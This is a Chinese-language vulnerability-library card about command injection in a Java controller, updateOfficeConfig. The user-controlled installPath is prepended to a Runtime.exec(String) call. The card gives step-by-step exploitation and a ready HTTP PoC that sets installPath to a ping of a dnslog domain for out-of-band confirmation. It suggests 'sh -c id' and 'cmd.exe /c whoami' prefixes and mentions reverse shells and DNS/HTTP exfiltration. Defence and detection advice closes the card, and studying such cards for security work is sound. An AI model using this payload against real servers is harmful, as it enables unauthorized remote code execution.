---
id: web-java-rce-runtime-exec-string-prefix-program-command-injection
title: Runtime.exec(String) 拼接参数命令注入：无 shell 元字符，但 installPath 前缀可控即可执行任意程序，|| 并非命令分隔符
type: scenario
domain: web
path: web/java/rce
technique: runtime-exec-string-concat-prefix-program-injection
aliases:
- updateOfficeConfig 命令注入
- installPath 命令注入
- configJson enabled YES
- Runtime.exec 拼接注入
- 管道符不是 shell 分隔符
- soffice 启动参数注入
- 前缀程序可控
tags:
- java
- spring-mvc
- command-injection
- runtime-exec
- stringtokenizer
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V715
  verified_at: '2026-11-14T01:39:43+08:00'
  notes: 已对照原文与 9 张截图核对：updateOfficeConfig 的 enabled=YES→getConnectStatus 失败→startService 路径（img03）、configJson 中 installPath=ping -n 20 7d1pyz.dnslog.cn || （img04 的 %7C%7C）、DNS 日志解析记录（img05）均与卡片一致。对原文『|| 分割执行系统命令』的纠正有据：JDK Runtime.exec(String) 用 StringTokenizer 分词后交 ProcessBuilder，不经 shell，|| 和行尾 & 都只是普通参数；实际执行的是 installPath 首 token ping，sh -c/cmd /c 前缀可执行任意命令。合并的三个漏洞点（/show 文件读取、Zip Slip、/pub/** 未授权 getUser）有既有卡同 sink，维持作者合并判断。未验证点：未本机搭环境复跑；原文未标注产品/版本，未设 affected_versions。
---

## 一句话结论

控制器把 `configJson` 里的 `installPath`、`ip`、`port` 拼接成 `installPath + "program/soffice ... host=" + ip + ",port=" + port + ...` 后调用 `Runtime.getRuntime().exec(command)`；`Runtime.exec(String)` 不经过 shell，`||`/`;` 不会被解释为命令分隔符，但 `installPath` 位于命令最前面，攻击者把它设为 `ping -n 20 attacker` 就能让 Runtime 执行任意程序并带参数（DNS 带外验证），设为 `sh -c id` 一类前缀还可执行任意命令。

## 原理

- **代码路径**：`updateOfficeConfig` 读取请求里的 `configJson`，`JSONObject.parseObject` 后取 `enabled`；当 `enabled == "YES"` 且 `OpenOfficeUtil.getConnectStatus()` 返回失败（默认没有 office 连接）时，取出 `installPath/service_ip/service_port` 并调用 `startService(installPath, ip, port)`。
- **命令拼接**：`startService` 按操作系统拼 `command`——Windows 为 `installPath + "program\\soffice.exe -headless -accept=\"socket,host=" + ip + ",port=" + port + ";urp;StarOffice.ServiceManager\" -nofirststartwizard"`，Linux 为 `installPath + "program/soffice -headless -accept=\"socket,host=" + ip + ",port=" + port + ";urp;\" -nofirststartwizard &"`，然后 `Runtime.getRuntime().exec(command)`。
- **Runtime.exec(String) 的真实语义**：它用 `StringTokenizer` 按空白把字符串拆成 argv，再交给 `ProcessBuilder`，整个过程不启动 shell。因此 `||`、`;`、`&`、`>`、反引号都只是普通参数字符串，不会像 `sh -c` 那样被解释——原文把成功原因归结为「用 || 分割执行系统命令」并不准确。
- **为什么仍能执行**：用户可控的 `installPath` 拼在整条命令的最前面，它的第一个 token 就是 Runtime 实际执行的程序，后续 token 是参数。把 `installPath` 设为 `ping -n 20 7d1pyz.dnslog.cn `，实际进程是 `ping`，参数含 `-n 20 7d1pyz.dnslog.cn || program/soffice ...`；ping 会解析该域名，DNS 日志即证明命令执行。后面追加的 `program/soffice ...` 只是多余参数（ping 可能报错退出，但首个解析动作已经发生）。
- **如何获得任意命令**：选一个会解释自身参数的前缀程序即可，例如 `installPath = "sh -c id "`，token 序列为 `sh -c id program/soffice ...`，`sh` 执行 `id`，其余成为位置参数；Windows 下可用 `cmd.exe /c ...` 前缀。`exec(String)` 不处理引号，含空格的复杂命令需要借助 `$@`/管道技巧（见关联卡）。
- **前置条件**：`enabled=YES` 且当前 office 连接状态为 false 才会走到 `startService`；`configJson` 完全由请求控制，接口在原文中位于后台。
- **与 sh -c 型注入的区别**：如果代码用 `exec(new String[]{"sh","-c",cmd})`，`;`/`||` 会被 shell 解释（见关联卡）；本卡是 `exec(String)`，利用点只能是「控制命令前缀/参数位」，不能依赖 shell 元字符。

## 触发条件

- 控制器接收用户可控的 `installPath`、`ip`、`port`（如 `configJson`），并拼接后调用 `Runtime.getRuntime().exec(String)`；
- `enabled` 分支可达（`enabled=YES` 且 office 连接状态为失败）；
- 接口可达（后台登录或结合未授权/鉴权绕过）；
- 目标系统存在攻击者选择的前缀程序（`ping`、`sh`、`bash`、`cmd.exe` 等）。

## 利用步骤

1. **确认接口与参数**：找到 `updateOfficeConfig` 一类接口，确认 `configJson` 中的 `installPath/service_ip/service_port/enabled` 字段。
2. **带外验证**：设置 `enabled=YES`，`installPath="ping -n 20 <dnslog域名> "`（Linux 可用 `ping -c 3 <dnslog域名> `），`service_ip/service_port` 留空或任意；观察 DNS 日志是否出现目标来源解析，确认 `ping` 被执行。
3. **执行命令**：把 `installPath` 改为 `sh -c id `（Windows：`cmd.exe /c whoami `），利用前缀程序执行单条命令；复杂命令用 `bash -c $@|bash` 等单字符串技巧（见关联卡）。
4. **回显/外带**：命令输出可通过写 web 目录、DNS/HTTP 带外或反弹 shell 获取；注意 `exec(String)` 不解析引号与重定向。
5. **纠偏**：不要依赖原文 PoC 中的 `||` 作为分隔符——它只是 ping 的普通参数；真正起作用的是 `installPath` 前缀。

## PoC

```http
POST /updateOfficeConfig.do HTTP/1.1
Content-Type: application/x-www-form-urlencoded

configJson=%7B%22installPath%22%3A%22ping%20-n%2020%207d1pyz.dnslog.cn%20%22%2C%22service_ip%22%3A%22%22%2C%22service_port%22%3A%22%22%2C%22enabled%22%3A%22YES%22%7D
```

解码后的 configJson：

```json
{"installPath":"ping -n 20 7d1pyz.dnslog.cn ","service_ip":"","service_port":"","enabled":"YES"}
```

响应 `{"success":true,"message":"设置openoffice成功!"}` 后，DNS 日志出现目标解析即证明 `ping` 被执行。执行任意命令可直接把 `installPath` 换成 `sh -c id ` 或 `cmd.exe /c whoami `。

说明：原文 PoC 在 `installPath` 末尾还加了 `|| `，但 `Runtime.exec(String)` 不经过 shell，`||` 不会被解释；该字符对成功执行并非必要，实际生效的是「命令前缀变成攻击者指定的程序」。

## 变体与关联

- **变体（sh -c 型）**：若 sink 是 `Runtime.exec(new String[]{"sh","-c",cmd})`，则 `ip=1;id;` 这类 `;`/`||` 注入直接成立，见 [[web-java-rce-spring-actionnetworkcmd-ip-time-sh-c]]。
- **变体（单字符串反弹 shell）**：`exec(String)` 下复杂命令需用 `bash -c $@|bash 0 ...` 让 bash 重新解析，见 [[web-java-rce-runtime-exec-string-tokenizer-bash-revshell]]。
- **变体（ip/port 位注入）**：ip/port 被拼进带引号的 `-accept` 参数，但 `StringTokenizer` 不处理引号，空格仍会拆 token，可在这些位置追加参数或新的程序参数（效果弱于 installPath 前缀）。
- **防御对照**：不要用字符串拼接执行命令；用 `ProcessBuilder` 固定可执行文件与参数列表，`installPath` 做 canonical path 校验（必须位于允许目录），ip/port 做格式与范围校验。

## 检测与防御

- **代码层**：禁止 `Runtime.exec`/`ProcessBuilder` 接收用户可控字符串；固定程序路径，参数用数组传递；`installPath` 规范化后校验前缀目录，`ip` 用 `InetAddress` 解析校验，`port` 做整数范围校验。
- **接口层**：`updateOfficeConfig` 这类系统配置接口应仅管理员可达并做 CSRF 防护；对 `configJson` 字段做白名单。
- **检测**：请求体出现 `installPath` 含空格、`ping`/`sh`/`cmd` 等程序名；响应成功但随后出现异常子进程；主机侧监控 Web 进程拉起 `ping`/`sh`/`cmd.exe` 及 DNS 外联。
